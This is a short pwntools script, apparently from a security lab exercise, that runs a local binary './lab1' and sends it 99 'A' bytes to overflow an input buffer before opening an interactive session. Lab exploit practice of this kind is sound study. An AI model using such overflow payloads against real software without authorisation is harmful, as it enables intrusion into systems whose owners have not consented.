from pwn import *

p = process("./lab1")
payload = b'A' * 99
p.recvuntil(b":")
p.sendline(payload)
p.interactive()
